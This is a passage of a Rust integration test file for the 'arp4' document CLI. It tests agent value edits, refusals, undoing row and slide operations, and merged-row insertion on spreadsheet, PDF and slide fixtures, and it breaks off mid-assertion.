//! The edits an agent makes through the CLI alone: values of proposals, of
//! rows and slides operations insert and of empty cells, refusals naming the
//! edit, operations taken back, and exported candidates rendered.
use arp4_cli::{data::hash, documents::Store, excel::Workbook};
use serde_json::{Value, json};
use std::{collections::BTreeMap, fs, path::Path, process::Command};

fn fixture(name: &str) -> Vec<u8> {
    fs::read(
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/support/document-roundtrip/fixtures")
            .join(name),
    )
    .unwrap()
}

/// A project holding `name` as a proposal, adopted unless `adopt` is false.
fn project(name: &str, adopt: bool) -> (tempfile::TempDir, Store) {
    project_bytes(name, &fixture(name), adopt)
}

/// A project holding `bytes` as the original `name`, like [`project`].
fn project_bytes(name: &str, bytes: &[u8], adopt: bool) -> (tempfile::TempDir, Store) {
    let temp = tempfile::tempdir().unwrap();
    let store = Store::init(temp.path(), "docs").unwrap();
    fs::write(temp.path().join("docs").join(name), bytes).unwrap();
    store.import(&temp.path().join("docs").join(name)).unwrap();
    fs::write(temp.path().join("prompt.txt"), "Synthetic fixture").unwrap();
    if adopt {
        store
            .record(name, "fixture", "fixture", &temp.path().join("prompt.txt"))
            .unwrap();
        store.adopt(name).unwrap();
    }
    (temp, store)
}

fn cli(store: &Store, args: &[&str], expected: bool) -> Value {
    let output = Command::new(env!("CARGO_BIN_EXE_arp4"))
        .current_dir(&store.root)
        .args(["documents"])
        .args(args)
        .output()
        .unwrap();
    let reply: Value = serde_json::from_slice(&output.stdout)
        .unwrap_or_else(|_| panic!("{}", String::from_utf8_lossy(&output.stderr)));
    assert_eq!(output.status.success(), expected, "{args:?}: {reply}");
    reply
}

/// Runs `documents values` with the edits `changes`, based on the hashes
/// check --include-hashes gives, on the proposal when `proposal` is set.
fn values(store: &Store, id: &str, proposal: bool, changes: Value, expected: bool) -> Value {
    let mut check = vec!["check", "--include-hashes"];
    let mut target = vec![id];
    if proposal {
        check.extend([id, "--proposal"]);
        target = vec![id, "--proposal"];
    } else {
        check.push(id);
    }
    let checked = cli(store, &check, true);
    let item = &checked["items"][0];
    let request = json!({"base":item["content"],
        "source_sha256":item["source_sha256"],"actor":"agent","reason":"Edit through the CLI",
        "edits":changes});
    fs::write(
        store.root.join("edits.json"),
        serde_json::to_vec(&request).unwrap(),
    )
    .unwrap();
    let mut args = vec!["values"];
    args.extend(target);
    args.extend(["--input", "edits.json"]);
    cli(store, &args, expected)
}

/// The files of the document `id`, by name.
fn files(store: &Store, id: &str) -> BTreeMap<String, Vec<u8>> {
    arp4_cli::data::files(&store.document(id).unwrap())
        .unwrap()
        .into_iter()
        .map(|(name, path)| (name, fs::read(path).unwrap()))
        .collect()
}

/// Exports the reviewed document `id` to a candidate and returns its path.
fn export(store: &Store, id: &str, name: &str) -> std::path::PathBuf {
    cli(store, &["review", id, "--reviewer", "fixture"], true);
    let candidate = store.root.join(".arp/cache/export").join(name);
    cli(
        store,
        &[
            "export",
            id,
            "--out",
            candidate.to_str().unwrap(),
            "--no-render",
        ],
        true,
    );
    candidate
}

/// The value of each cell of `sheet` in the workbook `bytes`, by address.
fn cells(bytes: Vec<u8>, sheet: &str) -> BTreeMap<String, Value> {
    let book = Workbook::from_bytes(bytes).unwrap();
    let index = book.sheets.iter().position(|s| s["name"] == sheet).unwrap();
    book.cells[index]
        .iter()
        .map(|cell| (cell.address.to_string(), cell.value.clone()))
        .collect()
}

#[test]
fn values_reach_inserted_rows_and_empty_cells_while_operations_are_pending() {
    let (_temp, store) = project("order.xlsx", true);
    let checked = cli(&store, &["check", "order.xlsx", "--include-hashes"], true);
    assert_eq!(
        checked["items"][0]["source_sha256"],
        hash(&fixture("order.xlsx"))
    );
    let compact = cli(&store, &["check", "order.xlsx"], true);
    assert!(compact["items"][0].get("source_sha256").is_none());
    fs::write(store.root.join("rows.yml"), "- {A: 新規, B: 7, C: 10}\n").unwrap();
    cli(
        &store,
        &[
            "rows",
            "insert",
            "order.xlsx",
            "--sheet",
            "受注",
            "--after",
            "1",
            "--style-from",
            "2",
            "--values",
            "rows.yml",
            "--id",
            "ins1",
            "--reason",
            "New order",
        ],
        true,
    );
    // A cell is named where the sheet shows it now. The original's empty A4
    // is shown at A5 under the inserted row, and A4 shows the cell that was
    // A3: an address read before the insertion is refused by its value, and
    // told where that cell is now.
    let ambiguous = values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"A4","before":null,"after":"メモ"}]),
        false,
    );
    assert_eq!(ambiguous["error"]["code"], "before_mismatch", "{ambiguous}");
    assert_eq!(ambiguous["error"]["moved"]["shown_at"], "A5", "{ambiguous}");
    let written = values(
        &store,
        "order.xlsx",
        false,
        json!([
            {"sheet":"受注","element":"cell_ins1-1_F","before":null,"after":"備考あり"},
            {"sheet":"受注","element":"cell_ins1-1_A","before":"新規","after":"新規2"},
            {"sheet":"受注","cell":"A5","before":null,"after":"メモ"},
            {"sheet":"受注","cell":"B3","before":2,"after":4}
        ]),
        true,
    );
    assert_eq!(written["state"], "written", "{written}");
    assert_eq!(written["new_cells"], 2);
    assert_eq!(written["check"]["state"], "needs_review");
    let page = String::from_utf8(files(&store, "order.xlsx")["content/受注.yml"].clone()).unwrap();
    assert!(
        page.contains("備考: 備考あり") && page.contains("- text: メモ"),
        "{page}"
    );
    let mappings = String::from_utf8(files(&store, "order.xlsx")["mappings.yml"].clone()).unwrap();
    assert!(
        mappings.contains("value_edits:") && mappings.contains("actor: agent"),
        "{mappings}"
    );
    // A cell the original leaves empty is empty again when its value is cleared.
    let before_clear = files(&store, "order.xlsx")["content/受注.yml"].clone();
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"A5","before":"メモ","after":null}]),
        true,
    );
    let cleared =
        String::from_utf8(files(&store, "order.xlsx")["content/受注.yml"].clone()).unwrap();
    assert!(!cleared.contains("メモ"), "{cleared}");
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"A5","before":null,"after":"メモ"}]),
        true,
    );
    assert_eq!(
        files(&store, "order.xlsx")["content/受注.yml"],
        before_clear
    );
    // The same values again change nothing and record nothing.
    let repeated = values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"B3","before":4,"after":4}]),
        true,
    );
    assert_eq!(repeated["state"], "unchanged");
    // Of a request, only the edits changing a value are recorded.
    let mixed = values(
        &store,
        "order.xlsx",
        false,
        json!([
            {"sheet":"受注","cell":"B3","before":4,"after":5},
            {"sheet":"受注","cell":"A5","before":"メモ","after":"メモ"},
            {"sheet":"受注","element":"cell_ins1-1_D","before":null,"after":null}
        ]),
        true,
    );
    assert_eq!(mixed["state"], "written", "{mixed}");
    let candidate = export(&store, "order.xlsx", "order.xlsx");
    let report: Value =
        serde_json::from_slice(&fs::read(candidate.with_extension("xlsx.report.json")).unwrap())
            .unwrap();
    let records = report["value_edits"].as_array().unwrap();
    assert_eq!(records.len(), 4);
    // The record names the cell by its address in the original.
    assert_eq!(
        records[3]["edits"],
        json!([{"sheet":"受注","cell":"B2","before":4,"after":5}])
    );
    let written = cells(fs::read(&candidate).unwrap(), "受注");
    assert_eq!(written["A2"], "新規2");
    assert_eq!(written["F2"], "備考あり");
    assert_eq!(written["B3"], 5);
    // A4 of the original is A5 below the inserted row.
    assert_eq!(written["A5"], "メモ");
}

#[test]
fn refused_edits_name_the_edit_and_why() {
    let (_temp, store) = project("order.xlsx", true);
    let before = files(&store, "order.xlsx");
    for (edit, code) in [
        (
            json!({"sheet":"受注","shape":"xl/drawings/drawing9.xml#1","before":null,"after":"x"}),
            "target_not_found",
        ),
        (
            json!({"sheet":"受注","cell":"B5","before":null,"after":"x"}),
            "not_editable",
        ),
        (
            json!({"sheet":"受注","cell":"A2","before":"違う","after":"x"}),
            "before_mismatch",
        ),
        (
            json!({"sheet":"なし","cell":"A2","before":"x","after":"y"}),
            "sheet_not_found",
        ),
        (
            json!({"sheet":"受注","cell":"B2","before":2,"after":"abc"}),
            "value_type_mismatch",
        ),
        (
            json!({"sheet":"受注","cell":"E2","before":"=B2*C2","after":5}),
            "value_type_mismatch",
        ),
        (
            json!({"sheet":"受注","element":"cell_r9_Z","before":null,"after":"x"}),
            "target_not_found",
        ),
    ] {
        let refused = values(
            &store,
            "order.xlsx",
            false,
            json!([{"sheet":"受注","cell":"F2","before":"変更前","after":"変更後"}, edit]),
            false,
        );
        assert_eq!(refused["error"]["code"], code, "{refused}");
        assert_eq!(refused["error"]["edit"], 1, "{refused}");
        assert_eq!(files(&store, "order.xlsx"), before);
    }
    let duplicate = values(
        &store,
        "order.xlsx",
        false,
        json!([
            {"sheet":"受注","cell":"B2","before":2,"after":3},
            {"sheet":"受注","element":"cell_r2_B","before":2,"after":5}
        ]),
        false,
    );
    assert_eq!(duplicate["error"]["code"], "duplicate_target");
    // The writer of a PDF refuses a character its font lacks; the refusal
    // names the edit refused alone.
    let (_temp, store) = project("order.pdf", true);
    let refused = values(
        &store,
        "order.pdf",
        false,
        json!([
            {"sheet":"page-1","cell":"A1","before":"Synthetic order","after":"Synthetic ordex"},
            {"sheet":"page-2","cell":"A1","before":"Second page unchanged","after":"日本語"}
        ]),
        false,
    );
    assert_eq!(refused["error"]["code"], "writeback_refused", "{refused}");
    assert_eq!(refused["error"]["edits"], json!([1]));
}

#[test]
fn values_form_a_proposal_before_record() {
    let (_temp, store) = project("order.xlsx", false);
    let written = values(
        &store,
        "order.xlsx",
        true,
        json!([{"sheet":"受注","cell":"F2","before":"変更前","after":"成形後"}]),
        true,
    );
    assert_eq!(written["proposal"], true);
    assert_eq!(written["check"]["state"], "needs_record");
    // Every command names the proposal as this one did: the ID, and
    // --proposal beside it, wherever it stands.
    assert_eq!(
        written["next_actions"][0],
        "arp4 documents diff order.xlsx --proposal"
    );
    let status = cli(&store, &["status", "--proposal", "order.xlsx"], true);
    assert_eq!(status["items"][0]["state"], "needs_record", "{status}");
    cli(&store, &["status", "--proposal"], false);
    let diff = cli(&store, &["diff", "order.xlsx", "--proposal"], true);
    assert!(diff.to_string().contains("成形後"), "{diff}");
    cli(
        &store,
        &[
            "record",
            "order.xlsx",
            "--model",
            "fixture",
            "--actor",
            "agent",
            "--prompt",
            "prompt.txt",
        ],
        true,
    );
    cli(&store, &["adopt", "order.xlsx"], true);
    let page = String::from_utf8(files(&store, "order.xlsx")["content/受注.yml"].clone()).unwrap();
    assert!(page.contains("成形後"));
}

#[test]
fn operations_are_taken_back_with_what_they_did_to_the_content() {
    let (_temp, store) = project("order.xlsx", true);
    let before = files(&store, "order.xlsx");
    cli(
        &store,
        &[
            "rows",
            "delete",
            "order.xlsx",
            "--sheet",
            "受注",
            "--from",
            "3",
            "--id",
            "del1",
            "--reason",
            "Drop the kept row",
        ],
        true,
    );
    fs::write(store.root.join("rows.yml"), "- {A: 追加, B: 1, C: 2}\n").unwrap();
    cli(
        &store,
        &[
            "rows",
            "insert",
            "order.xlsx",
            "--sheet",
            "受注",
            "--after",
            "1",
            "--values",
            "rows.yml",
            "--id",
            "ins2",
            "--reason",
            "Add a row",
        ],
        true,
    );
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","element":"cell_ins2-1_A","before":"追加","after":"追加2"}]),
        true,
    );
    let listed = cli(&store, &["operations", "list", "order.xlsx"], true);
    let ids: Vec<&Value> = listed["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|o| &o["id"])
        .collect();
    assert_eq!(ids, [&json!("del1"), &json!("ins2")]);
    // The list pages like every other list: follow next_offset to the end.
    let first = cli(
        &store,
        &["operations", "list", "order.xlsx", "--limit", "1"],
        true,
    );
    assert_eq!(first["items"][0]["id"], "del1");
    assert_eq!(first["page"]["next_offset"], 1);
    let second = cli(
        &store,
        &[
            "operations",
            "list",
            "order.xlsx",
            "--limit",
            "1",
            "--offset",
            "1",
        ],
        true,
    );
    assert_eq!(second["items"][0]["id"], "ins2");
    assert_eq!(second["page"]["next_offset"], Value::Null);
    let refused = cli(
        &store,
        &["operations", "remove", "order.xlsx", "--id", "del1"],
        false,
    );
    assert_eq!(refused["error"]["code"], "operation_has_dependents");
    assert_eq!(refused["error"]["dependents"], json!(["ins2"]));
    let missing = cli(
        &store,
        &["operations", "remove", "order.xlsx", "--id", "nope"],
        false,
    );
    assert_eq!(missing["error"]["code"], "operation_not_found");
    let pending = files(&store, "order.xlsx");
    let planned = cli(
        &store,
        &[
            "operations",
            "remove",
            "order.xlsx",
            "--id",
            "ins2",
            "--dry-run",
        ],
        true,
    );
    assert_eq!(planned["state"], "planned");
    assert_eq!(files(&store, "order.xlsx"), pending);
    let removed = cli(
        &store,
        &["operations", "remove", "order.xlsx", "--id", "ins2"],
        true,
    );
    assert_eq!(removed["removed_values"], 3, "{removed}");
    let restored = cli(
        &store,
        &["operations", "remove", "order.xlsx", "--id", "del1"],
        true,
    );
    assert_eq!(restored["restored_values"], 6, "{restored}");
    let after = files(&store, "order.xlsx");
    // The content and its record are those before the operations, the value
    // edit of the inserted row gone with it.
    for name in ["content/受注.yml", "content/保持.yml", "mappings.yml"] {
        assert_eq!(
            String::from_utf8_lossy(&after[name]),
            String::from_utf8_lossy(&before[name]),
            "{name}"
        );
    }
    cli(&store, &["check", "order.xlsx"], true);
}

#[test]
fn value_edits_come_back_with_the_rows_a_deletion_taken_back_restores() {
    let (_temp, store) = project("order.xlsx", true);
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"A3","before":"保持する商品","after":"改めた商品"},
               {"sheet":"受注","cell":"B3","before":3,"after":4}]),
        true,
    );
    let edited = files(&store, "order.xlsx");
    cli(
        &store,
        &[
            "rows",
            "delete",
            "order.xlsx",
            "--sheet",
            "受注",
            "--from",
            "3",
            "--id",
            "del1",
            "--reason",
            "Drop the edited row",
        ],
        true,
    );
    let restored = cli(
        &store,
        &["operations", "remove", "order.xlsx", "--id", "del1"],
        true,
    );
    assert_eq!(restored["reapplied_edits"], 2, "{restored}");
    let after = files(&store, "order.xlsx");
    for name in ["content/受注.yml", "mappings.yml"] {
        assert_eq!(
            String::from_utf8_lossy(&after[name]),
            String::from_utf8_lossy(&edited[name]),
            "{name}"
        );
    }
    cli(&store, &["check", "order.xlsx"], true);
}

#[test]
fn slide_copies_take_values_and_slide_operations_are_taken_back() {
    let (_temp, store) = project("order.pptx", true);
    let before = files(&store, "order.pptx");
    cli(
        &store,
        &[
            "slides",
            "insert",
            "order.pptx",
            "--from",
            "slide-1",
            "--after",
            "slide-2",
            "--id",
            "dup1",
            "--reason",
            "Copy",
        ],
        true,
    );
    values(
        &store,
        "order.pptx",
        false,
        json!([{"sheet":"dup1","element":"cell_r1_A","before":"Synthetic order","after":"Copy title"}]),
        true,
    );
    assert!(
        String::from_utf8_lossy(&files(&store, "order.pptx")["content/dup1.yml"])
            .contains("Copy title")
    );
    cli(
        &store,
        &[
            "slides",
            "delete",
            "order.pptx",
            "--slide",
            "slide-2",
            "--id",
            "dels",
            "--reason",
            "Drop",
        ],
        true,
    );
    let restored = cli(
        &store,
        &["operations", "remove", "order.pptx", "--id", "dels"],
        true,
    );
    assert_eq!(restored["restored_pages"], json!(["content/slide-2.yml"]));
    let removed = cli(
        &store,
        &["operations", "remove", "order.pptx", "--id", "dup1"],
        true,
    );
    assert_eq!(removed["removed_pages"], json!(["content/dup1.yml"]));
    assert_eq!(files(&store, "order.pptx"), before);
}

/// A state transition table laid out over two rows a state: its name and
/// note merged down both, a row of transitions and one of actions.
fn transition_table() -> Vec<u8> {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:A2", "状態", HEAD);
    sheet.merge("B1:B2", "区分", HEAD);
    sheet.merge("C1:D1", "イベント", HEAD);
    sheet.put("C2", "引当", HEAD);
    sheet.put("D2", "出荷", HEAD);
    sheet.merge("E1:E2", "備考", HEAD);
    for (top, state, transitions, actions, note) in [
        (
            3,
            "10 受付済",
            ["20 引当済", "×"],
            ["在庫引当", "エラー E201"],
            "初期状態",
        ),
        (
            5,
            "20 引当済",
            ["－", "30 出荷済"],
            ["（無視）", "出荷指示"],
            "引当後",
        ),
    ] {
        sheet.merge(&format!("A{top}:A{}", top + 1), state, BODY);
        sheet.merge(&format!("E{top}:E{}", top + 1), note, BODY);
        sheet.put(&format!("B{top}"), "遷移先", BODY);
        sheet.put(&format!("B{}", top + 1), "処理", BODY);
        for (column, transition, action) in [
            ("C", transitions[0], actions[0]),
            ("D", transitions[1], actions[1]),
        ] {
            sheet.put(&format!("{column}{top}"), transition, BODY);
            sheet.put(&format!("{column}{}", top + 1), action, BODY);
        }
    }
    workbook(vec![("遷移".into(), sheet)])
}

#[test]
fn inserted_rows_copy_the_merges_of_style_rows_laid_out_over_two_rows() {
    let id = "design.xlsx";
    let (_temp, store) = project_bytes(id, &transition_table(), true);
    fs::write(
        store.root.join("state.yml"),
        "- {A: 30 出荷済, B: 遷移先, D: －}
- {B: 処理, D: （無視）}
",
    )
    .unwrap();
    let insert = |extra: &[&str], expected: bool| {
        let mut args = vec![
            "rows",
            "insert",
            id,
            "--sheet",
            "遷移",
            "--after",
            "6",
            "--values",
            "state.yml",
            "--id",
            "st30",
            "--reason",
            "Add a state",
        ];
        args.extend(extra);
        cli(&store, &args, expected)
    };
    // Row 6 alone, the row above, cuts the merges down the record on 5:6:
    // without --style-from, the new record takes the rows of that record.
    let chosen = insert(&["--dry-run"], true);
    assert_eq!(chosen["operation"]["style_from"], 5, "{chosen}");
    assert_eq!(chosen["operation"]["style_rows"], 2, "{chosen}");
    assert_eq!(chosen["operation"]["merges"], true, "{chosen}");
    assert!(
        chosen["style_chosen"]
            .as_str()
            .is_some_and(|why| why.contains("rows 5:6")),
        "{chosen}"
    );
    assert!(chosen["warnings"].is_null(), "{chosen}");
    let odd = insert(&["--style-from", "5:6", "--count", "3"], false);
    assert_eq!(odd["error"]["code"], "count_mismatch", "{odd}");
    fs::write(
        store.root.join("one.yml"),
        "- {A: x}
",
    )
    .unwrap();
    let uneven = cli(
        &store,
        &[
            "rows",
            "insert",
            id,
            "--sheet",
            "遷移",
            "--after",
            "6",
            "--values",
            "one.yml",
            "--style-from",
            "5:6",
            "--reason",
            "Add",
        ],
        false,
    );
    assert_eq!(uneven["error"]["code"], "invalid_count", "{uneven}");
    let written = insert(&["--style-from", "5:6"], true);
    assert_eq!(written["operation"]["style_rows"], 2, "{written}");
    assert_eq!(written["operation"]["merges"], true);
    // A value in a merged range's other cell is refused, as Excel would hide it.
    let hidden = values(
        &store,
        id,
        false,
        json!([{"sheet":"遷移","element":"cell_st30-2_A","before":null,"after":"x"}]),
        false,
    );
    assert_eq!(hidden["error"]["code"], "validation_failed", "{hidden}");
    // The note merged down the new rows takes a value in its first cell.
    values(
        &store,
        id,
        false,
        json!([{"sheet":"遷移","element":"cell_st30-1_E","before":null,"after":"最終状態"}]),
        true,
    );
    let candidate = export(&store, id, id);
    let book = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let merges: Vec<&str> = book.sheets[0]["merges"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m.as_str().unwrap())
        .collect();
    for merge in ["A7:A8", "E7:E8", "A3:A4", "A5:A6", "C1:D1"] {
        assert!(merges.contains(&merge), "{merge} not in {merges:?}");
    }
    let written = cells(fs::read(&candidate).unwrap(), "遷移");
    assert_eq!(written["A7"], "30 出荷済");
    assert_eq!(written["E7"], "最終状態");
    assert_eq!(written["D8"], "（無視）");
    cli(
        &store,
        &[
            "apply",
            id,
            "--reviewer",
            "fixture",
            "--reason",
            "fixture",
            "--layout-reviewed",
        ],
        true,
    );
    // The new rows read like the state they copied: the name merged down
    // both heads them alike.
    let elements = store.elements(id, false).unwrap();
    let table = elements["pages"]["sheet-1"]["element_metadata"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["type"] == "table")
        .unwrap()
        .clone();
    let row_of = |id: &str| {
        table["rows"]
            .as_array()
            .unwrap()
            .iter()
            .find(|row| {
                row["cells"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .any(|c| c["id"] == id)
            })
            .cloned()
            .unwrap()
    };
    let headers = |id: &str| {
        row_of(id)["cells"]
            .as_array()
            .unwrap()
            .iter()
            .find(|c| c["id"] == id)
            .unwrap()["headers"]
            .clone()
    };
    for (copied, original, name, copied_name) in [
        ("cell_st30-1_B", "cell_r5_B", "cell_r5_A", "cell_st30-1_A"),
        ("cell_st30-2_B", "cell_r6_B", "cell_r5_A", "cell_st30-1_A"),
    ] {
        let expected: Vec<Value> = headers(original)
            .as_array()
            .unwrap()
            .iter()
            .map(|h| {
                if *h == name {
                    json!(copied_name)
                } else {
                    h.clone()
                }
            })
            .collect();
        assert_eq!(headers(copied), json!(expected), "{copied}");
    }
}

/// A workbook of 10-character columns holding short texts: wrapped in a row
/// Excel fits (A1), wrapped in a fixed row (A2), not wrapped before an empty
/// cell and a filled one (A3), not wrapped (A4), and wrapped across two
/// merged cells (A5).
fn layout_book() -> Vec<u8> {
    use std::io::Write;
    const MAIN: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
    const REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
    let text = |cell: &str, style: u32, text: &str| {
        format!(r#"<c r="{cell}" s="{style}" t="inlineStr"><is><t>{text}</t></is></c>"#)
    };
    let sheet = format!(
        r#"<worksheet xmlns="{MAIN}"><cols><col min="1" max="3" width="10" customWidth="1"/></cols><sheetData><row r="1">{}</row><row r="2" ht="15" customHeight="1">{}</row><row r="3">{}{}</row><row r="4">{}</row><row r="5">{}</row></sheetData><mergeCells count="1"><mergeCell ref="A5:B5"/></mergeCells></worksheet>"#,
        text("A1", 1, "概要"),
        text("A2", 1, "概要"),
        text("A3", 0, "名称"),
        text("C3", 0, "備考"),
        text("A4", 0, "名称"),
        text("A5", 1, "概要"),
    );
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (name, content) in [
        (
            "[Content_Types].xml",
            r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/></Types>"#.to_owned(),
        ),
        (
            "_rels/.rels",
            format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/officeDocument" Target="xl/workbook.xml"/></Relationships>"#),
        ),
        (
            "xl/workbook.xml",
            format!(r#"<workbook xmlns="{MAIN}" xmlns:r="{REL}"><sheets><sheet name="概要" sheetId="1" r:id="rId1"/></sheets></workbook>"#),
        ),
        (
            "xl/_rels/workbook.xml.rels",
            format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{REL}/styles" Target="styles.xml"/></Relationships>"#),
        ),
        (
            "xl/styles.xml",
            format!(r#"<styleSheet xmlns="{MAIN}"><fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts><fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills><borders count="1"><border/></borders><cellStyleXfs count="1"><xf/></cellStyleXfs><cellXfs count="2"><xf/><xf applyAlignment="1"><alignment wrapText="1"/></xf></cellXfs></styleSheet>"#),
        ),
        ("xl/worksheets/sheet1.xml", sheet),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(content.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

/// `values` warns of text that an estimate shows cut off in its cell, or
/// growing a row Excel fits to it, from the cell's size, wrapping and font;
/// a text that fits, or runs on over empty cells, takes no warning.
/// A revision history whose versions are records of one row or of two:
/// the version and date merged across their columns, and down the rows of a
/// version of two changes; each change its own row. Without `one_row` every
/// version is of two rows, and only the heading row is laid out in one.
fn revision_history(one_row: bool) -> Vec<u8> {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:B1", "版数", HEAD);
    sheet.merge("C1:D1", "改訂日", HEAD);
    sheet.merge("E1:F1", "改訂内容", HEAD);
    let mut top = 2;
    if one_row {
        sheet.merge("A2:B2", "1.0", BODY);
        sheet.merge("C2:D2", "2026/08/01", BODY);
        sheet.merge("E2:F2", "新規作成", BODY);
        top = 3;
    }
    for (version, date, changes) in [
        ("1.1", "2026/09/01", ["税率を追加", "区分を追加"]),
        ("1.2", "2026/10/01", ["件数を見直し", "採番を修正"]),
    ] {
        sheet.merge(&format!("A{top}:B{}", top + 1), version, BODY);
        sheet.merge(&format!("C{top}:D{}", top + 1), date, BODY);
        sheet.merge(&format!("E{top}:F{top}"), changes[0], BODY);
        sheet.merge(&format!("E{}:F{}", top + 1, top + 1), changes[1], BODY);
        top += 2;
    }
    workbook(vec![("履歴".into(), sheet)])
}

#[test]
fn a_style_row_cutting_a_record_of_two_rows_names_the_record_its_values_make() {
    let insert = |one_row: bool, values: &str, style_from: Option<&str>| {
        let id = "history.xlsx";
        let (_temp, store) = project_bytes(id, &revision_history(one_row), true);
        fs::write(store.root.join("version.yml"), values).unwrap();
        let mut args = vec![
            "rows",
            "insert",
            id,
            "--sheet",
            "履歴",
            "--after",
            "last",
            "--values",
            "version.yml",
            "--reason",
            "Add a version",
            "--dry-run",
        ];
        if let Some(style) = style_from {
            args.extend(["--style-from", style]);
        }
        cli(&store, &args, true)
    };
    let cut = |reply: &Value| {
        reply["warnings"]
            .as_array()
            .and_then(|warnings| {
                warnings
                    .iter()
                    .filter_map(Value::as_str)
                    .find(|w| w.contains("cut merges"))
            })
            .unwrap_or_else(|| panic!("no warning of the cut record: {reply}"))
            .to_owned()
    };
    let chosen = |reply: &Value, row: u64, rows: Option<u64>| {
        assert_eq!(reply["operation"]["style_from"], row, "{reply}");
        assert_eq!(reply["operation"]["style_rows"].as_u64(), rows, "{reply}");
        assert!(reply["style_chosen"].is_string(), "{reply}");
        assert!(reply["warnings"].is_null(), "{reply}");
    };
    let one = "- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n";
    // Without --style-from, a version of one change after a version of two
    // takes the version of one row (row 2), not the row above it; the heading
    // row has the same merges but not its format.
    chosen(&insert(true, one, None), 2, None);
    // With no version of one row, the record of two rows is named.
    let named = cut(&insert(false, one, None));
    assert!(!named.contains("--style-from 1"), "{named}");
    assert!(
        named.contains("--style-from 4:5 for a record of 2 rows"),
        "{named}"
    );
    // Given --style-from cutting the record, the warning names the record
    // and the command taking the operation back.
    let named = cut(&insert(true, one, Some("6")));
    assert!(
        named.contains("give --style-from 2")
            && named.contains("(documents operations remove history.xlsx "),
        "{named}"
    );
    // A second row leaving the merged columns empty continues the version.
    let two = "- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {E: 税率を変更}\n";
    chosen(&insert(true, two, None), 5, Some(2));
    // The version written again on its second row is one record repeated.
    let repeated = "- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {A: \"1.3\", C: 2026/12/12, E: 税率を変更}\n";
    let named = cut(&insert(true, repeated, None));
    assert!(
        named.contains("write the same values") && named.contains("give --style-from 5:6"),
        "{named}"
    );
    // So is the version alone written again, the date left to the first row.
    let partly = "- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {A: \"1.3\", E: 税率を変更}\n";
    let named = cut(&insert(true, partly, None));
    assert!(
        named.contains("write the same values")
            && named.contains("1 record(s) of 2 row(s)")
            && named.contains("give --style-from 5:6"),
        "{named}"
    );
    // A version of one change refused under the style rows of a version of
    // two is pointed to the version of one row, not to an empty second row.
    let (_temp, store) = project_bytes("history.xlsx", &revision_history(true), true);
    fs::write(store.root.join("version.yml"), one).unwrap();
    let refused = cli(
        &store,
        &[
            "rows",
            "insert",
            "history.xlsx",
            "--sheet",
            "履歴",
            "--after",
            "6",
            "--style-from",
            "5:6",
            "--values",
            "version.yml",
            "--reason",
            "Add a version",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_count", "{refused}");
    let message = refused["error"]["message"].as_str().unwrap_or_default();
    assert!(
        message.contains("1 record(s) of 1 row(s)")
            && message.contains("give --style-from 2 rather than adding empty rows"),
        "{refused}"
    );
    // Two versions of one change each are records of one row.
    let versions = "- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {A: \"1.4\", C: 2026/12/13, E: 税率を変更}\n";
    chosen(&insert(true, versions, None), 2, None);
}

#[test]
fn an_empty_item_padding_a_record_of_two_rows_names_the_record_of_one_row() {
    let warnings = |values: &str| {
        let (_temp, store) = project_bytes("history.xlsx", &revision_history(true), true);
        fs::write(store.root.join("version.yml"), values).unwrap();
        let reply = cli(
            &store,
            &[
                "rows",
                "insert",
                "history.xlsx",
                "--sheet",
                "履歴",
                "--after",
                "6",
                "--style-from",
                "5:6",
                "--values",
                "version.yml",
                "--reason",
                "Add a version",
                "--dry-run",
            ],
            true,
        );
        reply["warnings"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
            .filter(|w| w.contains("write nothing"))
            .map(str::to_owned)
            .collect::<Vec<_>>()
    };
    // A version of one change written as a version of two with an empty
    // second row is pointed to the version of one row.
    let padded = warnings("- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {}\n");
    assert_eq!(padded.len(), 1, "{padded:?}");
    assert!(
